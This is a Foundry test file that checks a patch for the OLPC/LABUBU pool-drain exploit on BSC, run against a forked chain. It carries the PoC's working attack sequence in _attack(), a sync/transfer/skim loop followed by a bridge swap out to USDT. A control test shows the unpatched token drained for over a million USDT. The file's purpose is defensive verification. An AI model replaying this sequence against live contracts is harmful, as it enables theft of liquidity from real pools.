// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

// The PoC's own helper contracts (BridgeSwapRouter, hooks, tax-exempt proxy) and constants, reused unchanged.
import "./OLPC_exp.sol";

// Patch verification for the OLPC / LABUBU pool drain (BSC, June 2026).
//
// The fix (patch/fix.diff): when OLPC leaves the OLPC/LABUBU pair, OLPCToken._update burns
// exactly `value` (the declared 100% buy tax) instead of `value * decimalsValue`. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/OLPCToken.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode. decimalsValue itself stays at the fork-block value 7,326,680,472,586,200,649.
//
// Run offline: _shared/run_poc.sh 2026-06-OLPC_exp --match-path test/OLPC_patch.sol -vv

contract OLPCPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x58815cdf9955121a6274680ab396a36fc9e00000.hex";
    uint256 constant OLPC_SEED = 10.143_931_370_302_072_322 ether;
    bytes32 constant SALT = keccak256("OLPC_patch");

    IERC20 constant olpc = IERC20(OLPC);
    IERC20 constant labubu = IERC20(LABUBU);
    IERC20 constant usdt = IERC20(USDT_TOKEN);
    IPancakePair constant pair = IPancakePair(OLPC_LABUBU_PAIR);

    BridgeSwapRouter private bridgeRouter;
    TaxExemptBridgeProxy private bridgeProxy;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 105_326_392);
        vm.label(OLPC, "OLPC");
        vm.label(LABUBU, "LABUBU");
        vm.label(USDT_TOKEN, "USDT");
        vm.label(OLPC_LABUBU_PAIR, "OLPC/LABUBU Pair");

        // Same wiring as ContractTest.setUp() in test/OLPC_exp.sol. The fork state already holds
        // code at this test contract's first CREATE address, so the helpers use CREATE2.
        bridgeProxy = new TaxExemptBridgeProxy{salt: SALT}();
        bridgeRouter = new BridgeSwapRouter{salt: SALT}(address(bridgeProxy));
        PassThroughBridgeHook olpcHook = new PassThroughBridgeHook{salt: SALT}(OLPC);
        LabubuFeeHook labubuFeeHook = new LabubuFeeHook{salt: SALT}();
        bridgeRouter.setHook(OLPC, address(olpcHook));
        bridgeRouter.setHook(LABUBU, address(labubuFeeHook));
        bridgeProxy.approveToken(LABUBU, address(bridgeRouter));
        bridgeProxy.approveToken(LABUBU, PANCAKE_ROUTER);
        bytes32 taxExemptSlot = keccak256(abi.encode(address(bridgeProxy), uint256(42)));
        vm.store(LABUBU, taxExemptSlot, bytes32(uint256(1)));
        deal(OLPC, address(this), OLPC_SEED);
    }

    function _applyPatch() internal {
        vm.etch(OLPC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The body of ContractTest.testExploit() (test/OLPC_exp.sol), unchanged.
    function _attack() internal returns (uint256 profit) {
        uint256 beforeUsdt = usdt.balanceOf(address(this));
        uint256 reserveDecayTargetDivisor = 10;
        olpc.transfer(OLPC_LABUBU_PAIR, 1 ether);
        uint256 dustTransfer = _initialDustTransfer(reserveDecayTargetDivisor);
        for (uint256 i = 0; i < 20; i++) {
            pair.sync();
            olpc.transfer(OLPC_LABUBU_PAIR, dustTransfer);
            pair.skim(SKIM_RECEIVER);
            dustTransfer = dustTransfer / reserveDecayTargetDivisor;
        }
        pair.sync();
        olpc.transfer(OLPC_LABUBU_PAIR, 9 ether);
        bridgeRouter.swap(OLPC, 0, 1, USDT_TOKEN, address(this), 781_328_217_393);
        profit = usdt.balanceOf(address(this)) - beforeUsdt;
    }

    function _initialDustTransfer(uint256 reserveDecayTargetDivisor) private view returns (uint256) {
        uint256 pairBalance = olpc.balanceOf(OLPC_LABUBU_PAIR);
        uint256 targetBalance = pairBalance / reserveDecayTargetDivisor;
        uint256 burnScale = ICustomToken(OLPC).decimalsValue();
        uint256 skimAmount = (pairBalance - targetBalance + (burnScale - 1) / 2) / (burnScale - 1);
        return (skimAmount * 10_000) / 9000;
    }

    function _reserves() internal view returns (uint256 labubuReserve, uint256 olpcReserve) {
        (uint112 r0, uint112 r1,) = pair.getReserves(); // token0 = LABUBU, token1 = OLPC
        return (r0, r1);
    }

    /// Control: the unpatched OLPC lets the attack crush the pair's OLPC reserve and drain its LABUBU.
    function test_vulnerable_exploitDrainsPair() public {
        (uint256 labubuBefore, uint256 olpcBefore) = _reserves();
        uint256 profit = _attack();
        (uint256 labubuAfter, uint256 olpcAfter) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair OLPC reserve before", olpcBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair OLPC reserve after", olpcAfter, 18);
        emit log_named_decimal_uint("vulnerable: pair LABUBU lost", labubuBefore - labubuAfter, 18);
        assertGt(profit, 1_000_000 ether, "vulnerable OLPC should be exploitable");
        assertLt(olpcAfter, 10 ether, "OLPC reserve crushed");
    }

    /// The patched OLPC: the same attack completes but cannot shrink the reserve and gains nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertEq(ICustomToken(OLPC).decimalsValue(), 7_326_680_472_586_200_649, "misconfig still in storage");
        (uint256 labubuBefore, uint256 olpcBefore) = _reserves();
        uint256 profit = _attack();
        (uint256 labubuAfter, uint256 olpcAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("patched: pair OLPC reserve before", olpcBefore, 18);
        emit log_named_decimal_uint("patched: pair OLPC reserve after", olpcAfter, 18);
        emit log_named_decimal_uint("patched: pair LABUBU lost", labubuBefore - labubuAfter, 18);
        assertGe(olpcAfter, olpcBefore, "OLPC reserve not crushed");
        assertLt(labubuBefore - labubuAfter, 1 ether, "pair LABUBU not drained");
        assertLt(profit, 1 ether, "attacker gains under 1 USDT for its own ~10 OLPC");
    }

    /// The patched hook still taxes OLPC leaving the pair 100%, burning exactly the amount sent:
    /// skim() burns only the excess, and the pair's balance ends equal to its reserve.
    function test_patched_skimBurnsOnlyExcess() public {
        _applyPatch();
        pair.sync();
        (, uint256 olpcReserve) = _reserves();
        olpc.transfer(OLPC_LABUBU_PAIR, 1 ether); // 10% sell tax: 0.9 OLPC reaches the pair
        uint256 excess = olpc.balanceOf(OLPC_LABUBU_PAIR) - olpcReserve;
        assertEq(excess, 0.9 ether, "excess after the taxed transfer");

        uint256 deadBefore = olpc.balanceOf(BURN_ADDRESS);
        uint256 receiverBefore = olpc.balanceOf(SKIM_RECEIVER);
        pair.skim(SKIM_RECEIVER);
        assertEq(olpc.balanceOf(OLPC_LABUBU_PAIR), olpcReserve, "pair keeps exactly its reserve");
        assertEq(olpc.balanceOf(BURN_ADDRESS) - deadBefore, excess, "burned exactly the excess");
        assertEq(olpc.balanceOf(SKIM_RECEIVER), receiverBefore, "100% buy tax: receiver gets nothing");
    }

    /// An honest holder can still sell OLPC into the pair through the PancakeSwap router.
    function test_patched_sellThroughRouterStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        // LABUBU's own transfer hook needs a price source this fork snapshot does not hold for
        // non-exempt recipients; exempt alice in LABUBU (slot 42) as the PoC does for its proxy.
        vm.store(LABUBU, keccak256(abi.encode(alice, uint256(42))), bytes32(uint256(1)));
        olpc.transfer(alice, 5 ether);
        assertEq(olpc.balanceOf(alice), 5 ether, "plain transfer delivers the full amount");

        (uint256 labubuBefore, uint256 olpcBefore) = _reserves();
        address[] memory path = new address[](2);
        path[0] = OLPC;
        path[1] = LABUBU;
        uint256 aliceLabubuBefore = labubu.balanceOf(alice);
        vm.startPrank(alice);
        olpc.approve(PANCAKE_ROUTER, 5 ether);
        IPancakeRouter(payable(PANCAKE_ROUTER))
            .swapExactTokensForTokensSupportingFeeOnTransferTokens(5 ether, 1, path, alice, block.timestamp);
        vm.stopPrank();
        (uint256 labubuAfter, uint256 olpcAfter) = _reserves();

        uint256 got = labubu.balanceOf(alice) - aliceLabubuBefore;
        emit log_named_decimal_uint("patched: alice LABUBU for 5 OLPC", got, 18);
        assertEq(olpc.balanceOf(alice), 0, "alice sold her OLPC");
        assertGt(got, 0, "alice receives LABUBU");
        assertGt(olpcAfter, olpcBefore, "OLPC reserve grows");
        assertLt(labubuAfter, labubuBefore, "LABUBU reserve pays out");
        // Fair price: at most the constant-product quote for the full 5 OLPC.
        assertLe(labubuBefore - labubuAfter, (5 ether * labubuBefore) / olpcBefore, "no more than spot value");
    }
}
